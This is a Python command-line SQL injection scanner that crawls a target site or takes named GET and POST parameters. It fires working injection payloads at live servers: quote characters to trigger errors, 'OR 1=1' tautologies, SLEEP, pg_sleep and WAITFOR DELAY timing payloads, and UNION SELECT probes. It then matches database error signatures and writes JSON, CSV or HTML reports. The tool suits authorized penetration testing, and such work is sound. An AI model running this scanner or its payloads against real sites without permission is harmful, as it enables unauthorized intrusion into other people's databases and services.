import argparse
import csv
import difflib
import html
import json
import random
import re
import string
import time
from dataclasses import dataclass, asdict
from datetime import datetime, timezone
from typing import Dict, List, Optional

import requests
from urllib.parse import urlparse

from crawler import crawl

# ------------------------------- Config ------------------------------------

REQUEST_TIMEOUT_DEFAULT = 8
TIME_DELAY_DEFAULT = 5

# ------------------------------- Finding -----------------------------------

@dataclass
class Finding:
    technique: str
    method: str
    parameter: str
    payload: str
    evidence: str
    url: str
    elapsed_ms: Optional[int] = None
    confidence: str = "medium"  

# ------------------------------- Helpers -----------------------------------

def rand_marker(n: int = 6) -> str:
    alphabet = "acdefghjkmnpqrtuvwxyz"  
    return ''.join(random.choice(alphabet) for _ in range(n))

def inject_params(base_params: Dict[str, str], target: str, payload: str) -> Dict[str, str]:
    """
    Replace target parameter value with payload (classic injection approach).
    """
    params = base_params.copy()
    params[target] = payload
    return params

def do_request(session: requests.Session, url: str, method: str, params: Dict[str, str], timeout: int):
    if method == "GET":
        return session.get(url, params=params, timeout=timeout, allow_redirects=True)
    elif method == "POST":
        return session.post(url, data=params, timeout=timeout, allow_redirects=True)
    else:
        raise ValueError(f"Unsupported method {method}")

def normalize_html_for_compare(s: str) -> str:
    """
    Lightweight normalization to make content comparisons more robust:
    - drop scripts/styles
    - strip tags
    - collapse whitespace
    - lowercase
    """
    if not s:
        return ""
    s = re.sub(r"(?is)<(script|style).*?>.*?</\1>", " ", s)
    s = re.sub(r"(?s)<[^>]+>", " ", s)
    s = re.sub(r"\s+", " ", s).strip().lower()
    return s

def similarity(a: str, b: str) -> float:
    return difflib.SequenceMatcher(None, a, b).ratio()

# ------------------------- SQLi Detection Techniques -----------------------

def test_error_based(session, url, params, method, timeout=8) -> List[Finding]:
    """
    Look for well-known DB error signatures (curated list, case-insensitive).
    """
    findings: List[Finding] = []

    error_patterns = [
        # MySQL / MariaDB
        r"you have an error in your sql syntax",
        r"warning:\s*mysql", r"mysqli?_error", r"unknown column",
        r"supplied argument is not a valid mysql",
        r"sql syntax.*?mysql",

        # PostgreSQL
        r"pg_query\(", r"pg_exec\(", r"psql:\s*fatal", r"org\.postgresql\.",

        # SQL Server
        r"unclosed quotation mark after the character string",
        r"microsoft sql server", r"sqlserverexception",

        # Oracle
        r"ora-\d{5}", r"oracle error", r"quoted string not properly terminated",

        # SQLite / JDBC / ODBC / DB2
        r"sqlite(error| exception|3::|_error)", r"sqlite\.jdbc",
        r"odbc sql", r"jdbc\.sql", r"db2 sql error",

        # Generic parser phrases
        r"near\s+[\"']?[^\"']+[\"']?\s*: syntax error",
        r"unterminated (string|quoted string)",
    ]
    compiled = [re.compile(pat, re.I) for pat in error_patterns]
    payloads = ["'", "\"", "`", "')", "\")", "';", "\";", "`;"]

    for p in params:
        for pl in payloads:
            try:
                r = do_request(session, url, method, inject_params(params, p, pl), timeout)
                body = r.text or ""
                if r.status_code >= 500:
                    findings.append(Finding("error-based", method, p, pl,
                                            f"HTTP {r.status_code} after injection", url,
                                            confidence="medium"))
                    continue
                for rx in compiled:
                    if rx.search(body):
                        findings.append(Finding("error-based", method, p, pl,
                                                f"DB error signature: {rx.pattern}", url,
                                                confidence="high"))
                        break
            except Exception:
                continue
    return findings


def test_boolean_based(session, url, params, method, timeout=8) -> List[Finding]:
    """
    Boolean-based using tautology vs contradiction; compare normalized content.
    """
    findings: List[Finding] = []
    true_payload = "' OR '1'='1'-- "
    false_payload = "' AND '1'='0'-- "

    for p in params:
        try:
            r_true = do_request(session, url, method, inject_params(params, p, true_payload), timeout)
            r_false = do_request(session, url, method, inject_params(params, p, false_payload), timeout)

            nt = normalize_html_for_compare(r_true.text)
            nf = normalize_html_for_compare(r_false.text)

            sim = similarity(nt, nf)
            len_diff = abs(len(nt) - len(nf))

            if sim <= 0.85 and len_diff > 50:
                findings.append(Finding("boolean-based", method, p, true_payload,
                                        f"True/false responses diverge (sim={sim:.2f}, Δlen={len_diff})",
                                        url, confidence="medium"))
        except Exception:
            continue
    return findings


def test_blind_fingerprint(session, url, params, method, timeout=8) -> List[Finding]:
    """
    Strong blind SQLi via response fingerprinting:
      - baseline vs true vs false normalized content
      - compare three-way similarity
    """
    findings: List[Finding] = []
    try:
        baseline = do_request(session, url, method, params, timeout)
        nb = normalize_html_for_compare(baseline.text)
    except Exception:
        nb = ""

    true_payload = "' OR '1'='1'-- "
    false_payload = "' AND '1'='0'-- "

    for p in params:
        try:
            r_true = do_request(session, url, method, inject_params(params, p, true_payload), timeout)
            r_false = do_request(session, url, method, inject_params(params, p, false_payload), timeout)

            nt = normalize_html_for_compare(r_true.text)
            nf = normalize_html_for_compare(r_false.text)

            sim_tf = similarity(nt, nf)
            sim_tb = similarity(nt, nb) if nb else 0.0
            sim_fb = similarity(nf, nb) if nb else 0.0


            if (sim_tf <= 0.80 and abs(sim_tb - sim_fb) >= 0.10) or (sim_tf <= 0.72):
                conf = "high" if sim_tf <= 0.70 and abs(sim_tb - sim_fb) >= 0.15 else "medium"
                findings.append(Finding(
                    "blind-fingerprint",
                    method,
                    p,
                    true_payload,
                    f"Content diff (sim T/F={sim_tf:.2f}, T/B={sim_tb:.2f}, F/B={sim_fb:.2f})",
                    url,
                    confidence=conf
                ))
        except Exception:
            continue
    return findings


def test_time_based(session, url, params, method, timeout=8, delay_threshold=5) -> List[Finding]:
    findings: List[Finding] = []
    payloads = [
        f"' OR SLEEP({delay_threshold})-- ",
        f"' AND SLEEP({delay_threshold})-- ",
        f"' OR pg_sleep({delay_threshold})-- ",
        f"'; WAITFOR DELAY '0:0:{delay_threshold}'--"
    ]

    for p in params:
        for pl in payloads:
            inj = inject_params(params, p, pl)
            try:
                start = time.time()
                do_request(session, url, method, inj, timeout + delay_threshold + 1)
                elapsed = time.time() - start
                if elapsed >= delay_threshold:
                    findings.append(Finding("time-based", method, p, pl,
                                            f"Delayed {elapsed:.2f}s", url,
                                            elapsed_ms=int(elapsed * 1000),
                                            confidence="high"))
                    break
            except Exception:
                continue
    return findings


def test_union_based(session, url, params, method, timeout=8, fast=False) -> List[Finding]:
    findings: List[Finding] = []

    def payloads_with_marker(m: str) -> List[str]:
        if fast:
            return [
                f"' UNION SELECT '{m}'-- ",
                f"' UNION SELECT NULL,'{m}'-- ",
            ]
        return [
            f"' UNION ALL SELECT '{m}'-- ",
            f"' UNION ALL SELECT NULL,'{m}'-- ",
            f"' UNION ALL SELECT NULL,'{m}',NULL-- ",
            f"' UNION ALL SELECT NULL,'{m}',NULL,NULL-- ",
            f"' UNION ALL SELECT NULL,'{m}',NULL,NULL,NULL-- ",
            f"' UNION ALL SELECT NULL,'{m}',NULL,NULL,NULL,NULL-- ",
            f"' UNION ALL SELECT NULL,'{m}',NULL,NULL,NULL,NULL,NULL-- ",
            f"' UNION ALL SELECT NULL,'{m}',NULL,NULL,NULL,NULL,NULL,NULL-- ",
        ]

    for p in params:
        m = rand_marker()
        for pl in payloads_with_marker(m):
            try:
                r = do_request(session, url, method, inject_params(params, p, pl), timeout)
                if r.status_code == 200 and m in (r.text or ""):
                    findings.append(Finding("union-based", method, p, pl,
                                            f"Marker '{m}' reflected in response", url,
                                            confidence="high"))
                    break
            except Exception:
                continue
    return findings

# ------------------------------- Reporting ---------------------------------

def write_reports(findings: List[Finding], url: str, write_json: bool, write_csv: bool, write_html: bool, out_prefix: Optional[str] = None) -> List[str]:
    paths: List[str] = []
    if not findings:
        return paths
    parsed = urlparse(url)
    host = parsed.netloc or 'report'
    timestamp = datetime.now(timezone.utc).strftime('%Y%m%d-%H%M%S')
    prefix = out_prefix or f"sqli_{host}_{timestamp}"

    if write_json:
        p = f"{prefix}.json"
        with open(p, 'w', encoding='utf-8') as f:
            json.dump([asdict(x) for x in findings], f, indent=2, ensure_ascii=False)
        paths.append(p)

    if write_csv:
        p = f"{prefix}.csv"
        with open(p, 'w', newline='', encoding='utf-8') as f:
            w = csv.writer(f)
            w.writerow(["technique", "method", "parameter", "payload", "evidence", "url", "elapsed_ms", "confidence"])
            for x in findings:
                w.writerow([x.technique, x.method, x.parameter, x.payload, x.evidence, x.url, x.elapsed_ms or "", x.confidence])
        paths.append(p)

    if write_html:
        p = f"{prefix}.html"
        with open(p, 'w', encoding='utf-8') as f:
            f.write("<html><head><meta charset='utf-8'><title>SQLi Scan Report</title>\n")
            f.write("<style>body{font-family:system-ui,Arial,sans-serif;padding:20px}table{border-collapse:collapse;width:100%}th,td{border:1px solid #ddd;padding:8px}th{background:#f6f6f6;text-align:left}tr:nth-child(even){background:#fafafa}.tag{display:inline-block;padding:2px 6px;border-radius:6px;background:#eef}</style>")
            f.write("</head><body>")
            f.write(f"<h1>SQL Injection Scan Report</h1><p><b>Target:</b> {html.escape(url)}</p>")
            f.write(f"<p><b>Findings:</b> {len(findings)}</p>")
            f.write("<table><thead><tr><th>#</th><th>Technique</th><th>Method</th><th>Parameter</th><th>Payload</th><th>Evidence</th><th>URL</th><th>Elapsed (ms)</th><th>Confidence</th></tr></thead><tbody>")
            for i, x in enumerate(findings, 1):
                f.write("<tr>")
                f.write(f"<td>{i}</td>")
                f.write(f"<td><span class='tag'>{html.escape(x.technique)}</span></td>")
                f.write(f"<td>{html.escape(x.method)}</td>")
                f.write(f"<td>{html.escape(x.parameter)}</td>")
                f.write(f"<td><code>{html.escape(x.payload)}</code></td>")
                f.write(f"<td>{html.escape(x.evidence)}</td>")
                f.write(f"<td>{html.escape(x.url)}</td>")
                f.write(f"<td>{html.escape(str(x.elapsed_ms or ''))}</td>")
                f.write(f"<td>{html.escape(x.confidence)}</td>")
                f.write("</tr>")
            f.write("</tbody></table>")
            f.write("<p style='margin-top:24px;color:#666'>Generated: " + datetime.now(timezone.utc).isoformat() + "</p>")
            f.write("</body></html>")
        paths.append(p)

    return paths

# ------------------------------- Runner ------------------------------------

def run_sqli_tests(url: str, method: str, params: List[str], args=None) -> List[Finding]:
    findings: List[Finding] = []

    session = requests.Session()
    if args:
        session.headers.update({'User-Agent': args.user_agent})
        if getattr(args, "cookie", None):
            for c in args.cookie:
                if '=' in c:
                    name, value = c.split('=', 1)
                    session.cookies.set(name.strip(), value.strip())
        if getattr(args, "header", None):
            for h in args.header:
                if ':' in h:
                    k, v = h.split(':', 1)
                    session.headers[k.strip()] = v.strip()

    base_params = {k: args.value if args else "test" for k in params}

    print(f"\n[***] Testing {method} parameters for {url}...")

    # Determine which techniques to run
    selected = getattr(args, "techniques", None)
    fast = bool(getattr(args, "fast", False))
    blind_strong = bool(getattr(args, "blind_strong", False))

  
    techniques = {
        "error": lambda: test_error_based(session, url, base_params, method, args.timeout if args else 8),
        "boolean": lambda: test_boolean_based(session, url, base_params, method, args.timeout if args else 8),
        "blind": (lambda: test_blind_fingerprint(session, url, base_params, method, args.timeout if args else 8)) if blind_strong else None,
        "time": (lambda: test_time_based(session, url, base_params, method,
                                         args.timeout if args else 8,
                                         args.delay_threshold if args else 5)) if not fast else None,
        "union": lambda: test_union_based(session, url, base_params, method,
                                          args.timeout if args else 8, fast=fast),
    }

    # Default technique set if none specified
    default_order = ["error", "boolean", "time", "union"]
    if blind_strong:
        default_order.insert(2, "blind")  

    run_list = selected if selected else default_order

    for name in run_list:
        func = techniques.get(name)
        if func is None:
            continue
        try:
            findings += func()
        except Exception:
            continue

    return findings

# ------------------------------- Main --------------------------------------

def main():
    parser = argparse.ArgumentParser(description="SQL Injection Scanner (multi-technique with crawl)")
    parser.add_argument('url', help='Target URL (e.g., http://example.com/search)')
    parser.add_argument('--get', nargs='*', help='GET parameter names (e.g., id q)')
    parser.add_argument('--post', nargs='*', help='POST parameter names (e.g., username password)')
    parser.add_argument('--value', default='test', help='Default value for untouched parameters (default: test)')
    parser.add_argument('--timeout', type=int, default=REQUEST_TIMEOUT_DEFAULT, help=f'Request timeout seconds (default: {REQUEST_TIMEOUT_DEFAULT})')
    parser.add_argument('--delay-threshold', type=int, default=TIME_DELAY_DEFAULT, help=f'Time-based delay seconds (default: {TIME_DELAY_DEFAULT})')
    parser.add_argument('--user-agent', default='SQLiScanner/2.0 (+authorized testing only)', help='Custom User-Agent header')
    parser.add_argument('--cookie', action='append', default=[], help='Cookie in name=value form (repeatable)')
    parser.add_argument('--header', action='append', default=[], help='Add arbitrary header, e.g., "X-Token: abc" (repeatable)')
    parser.add_argument('--json', action='store_true', help='Write JSON report')
    parser.add_argument('--csv', action='store_true', help='Write CSV report')
    parser.add_argument('--html', action='store_true', help='Write HTML report')
    parser.add_argument('--out-prefix', default=None, help='Custom output filename prefix')

    # options
    parser.add_argument("--crawl", action="store_true", help="Automatically crawl target for parameters")
    parser.add_argument("--crawl-depth", type=int, default=2, help="Maximum crawl depth (default: 2)")
    parser.add_argument("--no-dedup", action="store_true", help="Disable endpoint deduplication (enabled by default)")
    parser.add_argument("--fast", action="store_true", help="Skip time-based tests and reduce payloads for speed")
    parser.add_argument("--blind-strong", action="store_true", help="Enable strong blind SQLi fingerprinting")
    parser.add_argument("--techniques", type=lambda s: [x.strip().lower() for x in s.split(",")],
                        help="Comma-separated list of techniques to run (error,boolean,blind,time,union)")

    args = parser.parse_args()

    # --- Crawl Mode ---
    if args.crawl:
        print(f"[***] Crawling {args.url} for parameters...")
        endpoints = crawl(args.url, max_depth=args.crawl_depth, dedup=not args.no_dedup)

        if not endpoints:
            print("[-] No parameters discovered during crawl.")
        else:
            print(f"[+] Discovered {len(endpoints)} endpoints to test")
            all_findings: List[Finding] = []
            for ep in endpoints:
                print(f"[*] Testing {ep['method']} {ep['url']} params={ep['params']}")
                findings = run_sqli_tests(ep["url"], ep["method"], ep["params"], args)
                all_findings += findings
                if findings:
                    for f in findings:
                        print(f"  - {f.technique} | {f.method} | {f.parameter} | payload={f.payload} | evidence={f.evidence} | conf={f.confidence}")

            paths = write_reports(all_findings, args.url, write_json=args.json, write_csv=args.csv, write_html=args.html, out_prefix=args.out_prefix)
            if paths:
                print("\n[+] Reports written:")
                for p in paths:
                    print(f"    {p}")
        return

    # --- Manual Mode ---
    if not args.get and not args.post:
        parser.error('Provide at least one of --get or --post with parameter names, or use --crawl.')

    all_findings: List[Finding] = []
    if args.get:
        all_findings += run_sqli_tests(args.url, "GET", args.get, args)
    if args.post:
        all_findings += run_sqli_tests(args.url, "POST", args.post, args)

    if all_findings:
        print(f"[+] Potential issues found: {len(all_findings)}")
        for f in all_findings:
            print(f"  - {f.technique} | {f.method} | {f.parameter} | payload={f.payload} | evidence={f.evidence} | conf={f.confidence}")
    else:
        print("[-] No obvious SQLi indicators detected with current heuristics.")

    paths = write_reports(all_findings, args.url, write_json=args.json, write_csv=args.csv, write_html=args.html, out_prefix=args.out_prefix)
    if paths:
        print("\n[+] Reports written:")
        for p in paths:
            print(f"    {p}")

if __name__ == "__main__":
    main()